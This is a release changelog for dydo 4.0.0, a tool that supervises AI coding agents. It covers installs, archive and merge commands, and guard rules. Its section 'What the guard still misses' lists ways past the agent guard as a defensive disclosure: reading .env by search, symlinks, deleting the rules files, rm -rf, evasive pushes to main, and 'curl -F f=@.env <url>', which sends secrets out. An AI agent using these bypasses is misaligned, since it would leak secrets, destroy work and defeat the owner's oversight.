---
area: general
type: changelog
date: 2026-12-23
---

# dydo 4.0.0 - What changed, and what the guard still misses

What is different once you run 4.0.0. The steps to get there are in the
[4.0.0 upgrade notes](./dydo-4-0-0-captains-and-one-way-of-working.md#upgrade-steps).

## Installing dydo

- **A native program, with .NET built in,** on macOS and on Linux with glibc 2.27 or later, for x64 and arm64. `dotnet tool`
  fetches the one for your machine. On a busy Linux machine one call of the guard took 15 ms for `git status` and 14 ms for reading a file. In 3.6.0 those took
  662 ms and 276 ms.
- **Security fixes in .NET** reach that program only with a new dydo. Update dydo when a release says so.
- **On every other machine,** Windows and Alpine Linux included, `dotnet tool` gives you a dydo that runs on the installed .NET. On a .NET 10 older than 10.0.16 the guard works, dydo
  warns, and `map`, `survey`, `usage`, `merge` and `statechart resume` refuse to run.
- **An update is tried before it goes out.** The release takes a project from the last version to the new one on five
  kinds of machine, and its hooks must still refuse what they should.
- `eslint-plugin-dydo` is a file on the GitHub release. `dydo/reference/stacks/typescript.md` has the line that installs
  it. **For TypeScript use `dydo.configs.typescript`:** ESLint reads no `.ts` file until a config names it.

## Working with agents

- **One agent per ticket.** The agent that holds a ticket is its captain, whatever the ticket is. It
  does the work itself or splits it up. `code-writer`, `reviewer` and the other crew skills are gone.
  Their work is described in skills such as `implement` and `review`.
- **Reviews.** A review is its own Linear ticket. A problem that must be fixed now becomes a Bug under
  the ticket that was reviewed.
- **AGENTS.md** gains the section "How work happens here".
- **Specs.** A feature's spec is a Linear document on its Project, not a file in the repository.
- **Decision records.** `dydo check` looks up the principles a record cites in `applies:` and
  `weighed:`. A name it can't find is an error only when it could read your whole list of principles.
  Otherwise it is a warning.

## Commands

- **`dydo archive`** is the one command for removing branches and worktrees. `dydo archive clean` does
  what `dydo clean` did, and the old name still works. It saves uncommitted work first, now including
  files that Git ignores one by one, such as a `.env`, and `dydo archive restore <id>` brings it back. Entries that `dydo clean` made
  stay where they are until their 90 days are over, and `restore` reads them too. New entries are kept
  for 90 days from `archive clean`, and for 30 days from `archive branch` and `archive worktree`.
  An entry goes only when its time is over.
  - **A full archive no longer drops old entries.** `archive clean` keeps up to 1 GiB of uncommitted work,
    or what `clean.archiveSizeCapMb` in `dydo.json` says. It leaves a worktree alone when its work
    wouldn't fit, and says what is large and how to go on. `dydo clean` deleted the oldest entries
    instead.
  - `dydo archive list` gets longer: each squash-merged branch that `archive clean` deletes leaves an
    entry with its commits.
  - **`archive branch` and `archive worktree` delete the branch on the remote too.**
    `dydo archive restore <id> --remote` brings it back, for 30 days and from the same machine only.
  - Those two refuse a remote that isn't on github.com. There, `archive clean` still removes worktrees and
    the branches that are merged. Any other branch you delete yourself, because the guard stops agents
    from doing it.
  - A question to a remote ends after 30 seconds, a fetch after 10 minutes. What dydo could not check stays, with the reason.
    **A push to delete or restore a remote branch has no time limit.** A credential helper can still prompt you.
    Load a passphrase-protected SSH key into an agent before starting an unattended run.
  - `archive clean` says before it starts when the disk has no room for its copy, also in a dry run.
  - In a shallow clone it now recognises squash-merged branches. This needs Git 2.40.
  - Those two also need free space: 10% of the disk, and at least 5 GiB, has to stay free. Change that
    with `archive.reservePercent` and `archive.reserveBytes` in `dydo.json`.
  - `dydo archive` refuses more than `dydo clean` did, for example a worktree in the middle of a
    merge, one that was locked after the command started, or a submodule with work its remote lacks.
    It never deletes the default branch.
  - **`archive clean` doesn't save everything.** It leaves out folders that Git ignores as a whole, ignored links, what a
    clone or submodule ignores, its `.env` included, and clean clones whose remotes hold their commits and annotated tags.
    The warning names these as `NOT KEPT`. Build folders such as `node_modules` are an exception.
    `dydo archive worktree <path>` keeps every file, but refuses a worktree with a submodule or clone set up inside.
    Copy what you need out of it first.
    [Stop other writers first](./dydo-4-0-0-work-no-longer-lost.md#what-400-can-still-lose) to avoid losing work during cleanup or restore.
- **T3 worktrees.** If you use T3 Code, dydo leaves the worktrees in T3's folder alone and says that T3
  cleans them up. T3 does that only when you turn it on, under **Settings, Worktrees, Cleanup**. T3's
  cleanup keeps a worktree with uncommitted changes. It deletes ignored files, such as `.env`, without
  a copy.
- **`dydo code-check`** runs your project's own checks, the ones `testing.runner` in `dydo.json` names.
  It is the new name of `dydo gap-check`, which keeps working in 4.0.0.
- **`dydo test`** runs your tests through DYTEST, if you have it installed (see below).
- **`dydo check`** finds more: a docs folder that isn't there, a folder name such as `api.V2_Draft`, a date that is no real day.
  A page it can't parse no longer stops it. It names that page and checks the others.
  Without a project or indexed docs it exits `2`. It checks links to package READMEs.
  Heading anchors keep the words in inline code and emphasis.
  Empty fences no longer hide links. Examples and comments cannot supply a title.
  Warnings name duplicate decision keys and the actual path of `files-off-limits.md`.
  Even with inherited docs, `check --base` and `pr-ready` compare the linked branch.
- **`dydo fix`, `index` and `graph`** stay in the folder that `dydo.json` names, from any folder of the project. When it was
  missing they turned to a `docs/` folder nobody had named, and `fix` renamed files there.
  - `fix` leaves alone what your settings exclude, linked folders, and a Git repository inside your project. Before it
    refuses a rename it lists the links that lead to the file.
    It preserves navigation underscores and skips unsafe names. `[[target#Some Heading]]` becomes a
    link to `#some-heading` if that heading exists.
  - `index` keeps an index page you wrote or edited, and suggests the missing links. It rewrites only an untouched one.
    It advises repairing encoding in place after making a backup copy.
- **`dydo statechart`** no longer tries every combination of regions that always change together, which
  could use up all memory on a small model. When it draws a counterexample that repeats, it no longer
  shows a way out of the loop that the loop can't take. It also no longer refuses some correct charts.
  **When the config names no rule, it says so:** "Only the deadlock check ran.", or "No rule was checked." with that check
  off too. Both used to read like a pass, and still exit 0.
- **`dydo token-limit`** lists the files over the size limit. With `--base <branch>` it looks only at what
  changed since that branch. `dydo check --base <branch>` warns about documents that may need a look
  after your change.
- **`dydo usage`** shows which of your Claude and Codex accounts has quota left, and when the others
  are back. It needs CLIProxyAPI running on your machine.
- **`dydo merge`** is stricter:
  - It needs `LINEAR_API_KEY`. The pull request's PASS line names a Review ticket, and that ticket must
    be Done and hold the same PASS.
  - It sees every FAIL: on the Review ticket and in the pull request, also behind markup and in words such as `Round 6: FAIL`.
    That can refuse too much. A fresh Review, and a text without that line, are the way out.
  - When it can't tell whether a merge landed, it says so. It said "refused" before. Before you run it again, look whether the
    pull request is still open, at the same commit and into the branch you meant. If not, look at that branch instead.
  - It refuses a conflict before it writes anything, and a branch whose earlier merge was reverted
    until that work is back on it.
  - A required check that a GitHub ruleset ties to an app counts only when that app ran it.
  - It stops if GitHub returns a cut-off or incomplete list of checks. Earlier versions could miss a
    failed check that way. Run the same command again, unless it said that the merge may have landed.
  - It can land a pull request on `master` or `main` without your click, if you turn that on. The pull
    request must say it is two-way, meaning a revert undoes it, and its evidence must be complete. One
    that changes a `dydo.json` always waits for you.
- **DYTEST** is a separate test program. If your project has a
  `dytest.profile.json` with its gate turned on, `dydo merge` asks DYTEST before it lands a change to
  the source files that profile lists, and refuses without a green result. Without a profile nothing
  changes, and a note says that DYTEST covered nothing.
- **`dydo pr-ready`** refuses a branch that adds or changes a file over the size limit: 5,000 tokens unless `dydo.json` says
  otherwise, counted as bytes divided by 4. It passes over the files in your ignore list, and over the skill files dydo ships
  until you edit one. With `--opening` it checks a pull request
  whose review is still to come. It also reports a PASS line that names no Review ticket, which `dydo merge` would
  refuse later.
- **`dydo survey board <project>`** shows a Linear Project's open work: what has gone quiet, what runs, who holds it, the
  latest verdict, what is inside a ticket and what it waits for, and what waits on you.
  A ticket in progress with no open Review or sub-ticket counts as quiet two hours after its last change in Linear. Closing
  one of these starts the two hours again, and so does a comment such as `liveness 14:20 UTC: tests pass`, but not a reply.
  Sub-tickets labelled `should` or `nit` don't count.
- **`dydo survey <project>`** reads open tickets only. It
  calls a ticket `pickable` only when the ticket has the Type Feature, Bug, Review, Enablement or
  Prototype and no `nit` label. A ticket in `FutureFeature` stays out until you move it.
- **`dydo map`** is a roadmap now. It shows open tickets and those closed in the last 3 days, and left to right is time.
  - **Every ticket with sub-tickets has a map of its own.** Click the ticket to open it. The path at the top and the browser's
    Back lead out again. **Expand** shows the inside in place, one level deep.
  - **A bar on the card counts the work inside:** closed, in review, in progress and not started. A card shows as in progress
    when work inside it moves, whatever Linear says.
  - A card shows the ticket's due date from Linear, in red once an open ticket is past it.
  - A blocker stands left of what it blocks. A map too big to read whole opens at its newest end.
  - Verdicts and quiet tickets are not on the map. The board has them.
- **`survey` and `map` read once more** when Linear's answer has a gap, and then stop with an error. A gap could hide a ticket.
- **`dydo mode show`** says `unknown` and exits 2 when it can't read its file. It used to say `off`.
- **`dydo guard lift <minutes> [path]`** opens a protected file, such as `dydo.json`, for a limited
  time. Only you can run it, from your own terminal.
- **`dydo` written twice,** as in `dydo dydo check`, now runs nothing and exits 2. It used to run. Any other word before
  `code-check`, `test` or `statechart` ends the same way, no longer as a failed check.
- **Programs come from `PATH` only.** dydo no longer starts a `git`, `gh` or check runner that merely
  lies in the current folder.
- **Animatics, only if your project made some with a 4.0.0 preview or its own copy of the skill.** The
  first rebuild of each one stops and lists the files in the way, because nothing recorded who made
  them. Nothing is replaced. The `/animatic` skill then builds into a new folder by itself and tells
  you where. Older voice lines may be voiced again, which costs money if your voice is a paid one.
- **Your own voice command for animatics** gets the line to speak as one argument, or the build refuses it before
  anything is voiced and names a form that works. What your command does with that line isn't checked: one that hands it to `sh -c`,
  `eval` or `ssh` still runs it as code.

## Work that earlier versions could lose

`dydo clean`, `dydo init` and `dydo fix` lost work in some cases, and mostly said nothing.
[A page of its own](./dydo-4-0-0-work-no-longer-lost.md) has the cases that are cured, where to look for old damage, and what 4.0.0 can still lose.

## The guard refuses more

- `git branch -D`, `git worktree remove` and `git update-ref -d`. It points to `dydo archive`, which
  saves a copy first.
- A push to the default branch from another folder that the command names, such as
  `git -C ~/clone push` or `env -C ~/clone git push`. From a checkout on the default branch, an agent
  pushes another checkout's feature branch with `git -C <folder> push`. The bare `env -C` form stays
  refused there.
- Every `git push`, and every call that opens a pull request, when it can't start `git` at all.
- Every call whose check takes too long. It asks for a fresh call.

**It is quiet about more ordinary work:** `dotnet restore --locked-mode`, `npm ci` and `pnpm install --frozen-lockfile` with
`--ignore-scripts` or `--prefer-offline`, a reference between two C# projects, and `>/dev/null` beside a variable.

An agent can now open a pull request in another repository by naming its checkout:
`env -C /full/path gh pr create --repo OWNER/REPO`.

A sub-agent, which an agent starts inside its own session, may now also run `dydo archive`, `code-check`,
`statechart`, `survey`, `test`, `token-limit` and `usage`. **So a sub-agent can delete a branch, on the
remote too:** `dydo archive branch` and `dydo archive worktree` do that once they have saved a copy.

## What happens by itself

- `dydo init <host> --join`, which the updater runs, adds a hook that runs after an agent writes a
  file. It warns about a file past the token limit and about an HTML comment in a skill file. It
  never blocks.
- `dydo init` keeps an existing `AGENTS.md` and shows how to link the docs. If Claude and Codex
  share a settings file, separate the files and repeat your original command.
- Init and `dydo validate` warn when Git ignores either host's hook file. Commit the file for new
  clones. Each Codex user must review and trust the hooks.
- The setup pages and updater install `statechart` with its receipt on Windows and Linux.
  If you copied it without one, keep the whole folder outside `skills/` before reinstalling.
- `node setup-skills.mjs` links the new skills and removes the links of retired ones.
- Join links a new entry to the configured docs root and ignores local state even for `docs/`
  or `./docs`. Init checks whole `.gitignore` lines and keeps CRLF. Claude's local rules also
  allow `dydo archive clean`.
- After `dydo adopt 4.0.0`, the updater checks the staged version. Refresh the main checkout
  after the update lands.

## What the guard still misses

The guard stops accidents. It can't stop an agent that sets out to get around it, and it also misses
ordinary commands. Everything below gets through in 4.0.0, and did in 3.6.0. **So keep real secrets out of
folders your agents work in, commit and push often, and protect the default branch on GitHub too.**

What can happen to you:

- **A secret is printed by a search that never names its file.** `grep -rn KEY .`, `rg`, the Grep tool and
  `cat .e*` pass, and show what they find in an off-limits file. Some of these tools skip files that Git
  ignores. The guard doesn't make them.
- **Your path rules switch off.** They live in `dydo.json` and `dydo/files-off-limits.md`. After
  `git rm dydo.json`, or a switch to a branch or an old commit that has neither file, agents in that
  folder can read `.env` and change protected files. Nothing tells you. The rules return with the files.
- **A link goes around them.** After `ln -s dydo d2` an agent can change `d2/index.md`, and it can read an
  off-limits folder the same way.
- **A whole folder is deleted, protected files included.** `rm -rf ./*`, `rm -rf dydo` and `mv dydo old`
  pass. `git clean -fdx` deletes all that Git doesn't track, `.env` too. `find . -delete` takes everything,
  the `.git` folder with your history as well.
- **The default branch moves.** The guard misses a push when it can't read the folder or the branch from
  the command, as in `git -C $(pwd) push origin main`, `git push origin $BRANCH` and
  `git push origin "$(git branch --show-current)"`. It misses `git push origin HEAD:heads/main` and
  `git send-pack`, and raw `gh api` calls that move a branch or write a file on it. It also misses a
  push in another clone that stands on the default branch, while the agent's own folder doesn't:
  `(cd <clone>; git push)`, `git --git-dir=<clone>/.git push`, `GIT_DIR=<clone>/.git git push` and
  `sudo --chdir=<clone> git push`.

Other commands that change or delete a protected file, or read an off-limits one:

- **Started through another command, or by the full path:** `env rm`, `command rm`, `timeout 5 rm`,
  `nohup rm`, `xargs rm`, `/bin/rm`.
- **Tools the guard has no rule for:** `sort .env`, `base64 .env`, `curl -F f=@.env <url>`, which sends
  the file away, `curl -o <file>`, `wget -O <file>`, and editors such as `vim`. The guard knows a fixed
  list of commands. One outside it passes, even when it names the file.
- **Git itself:** `git checkout`, `git restore`, `git rm` and `git mv` on a protected file, and `git add`
  and `git show HEAD:.env` on an off-limits one.
- **Scripts and archives:** `node edit.mjs`, `python edit.py`, `tar -xf`. The guard doesn't look at what
  they do. It refuses code written into the command, as in `python -c`, but not every spelling:
  `python3.12 -c` and `node --eval` pass.
- **Some forms of common tools:** `sed -ni`, `sed --in-place=.bak`, `dd of=<file>`,
  `echo x |& tee <file>`, `rm dydo/ind*.md`, and a path with a doubled slash or `..`, as in
  `dydo//index.md` and `dydo/../dydo/index.md`.
- **A command that runs in another folder:** `rm index.md` when the agent's shell already stands in
  `dydo/`.
- **On Windows and in PowerShell** there are more, and this page doesn't list them.

And if the guard hits an error it didn't expect, it prints a warning and lets the call through.

## Mutation testing

Mutation testing puts small faults into your code and sees whether a test notices. DYTEST 0.2.0 can do it.
You start it by hand, and no gate asks for it. Know two things before you do:

- It ends with exit 1 even when your tests caught every fault. Read the result, not the exit code.
- It runs the faulty code as you, with access to your files and your desktop. One run opened a text
  editor. Run it only behind a shield. dydo's repository has one for its own code,
  `DynaDocs.Tests/mutation/run.sh`. Behind it the faulty code can't open anything on your desktop or
  change your files, but it can still read them. `dydo/guides/testing-mutation.md` explains it.

## Files Changed

- **Commands:** `Commands/` and `Services/`, above all archive, merge, survey, map, usage, the guard and
  the document checks; `Models/`, `Rules/` and `viewer/`.
- **Skills and templates:** `skills/`, `setup-skills.mjs`, `Scaffold/` and `third-party-notices/`.
- **Lint packages:** `lint/Dydo.Analyzers` and `lint/eslint-plugin-dydo`, both new.
- **Checks and release:** `.github/`, `DynaDocs.Tests/` and `tools/`.
- **Documents:** `dydo/guides/`, `dydo/reference/`, `dydo/understand/`, `dydo/project/decisions/`,
  `README.md`, and the changelog pages from 2026-11-10 on, most of which list their own files.

## Related

- [4.0.0 upgrade notes](./dydo-4-0-0-captains-and-one-way-of-working.md)
- [One archive command](./dyd-1261-one-archive-command.md)
- [Changelog](../../_changelog.md)
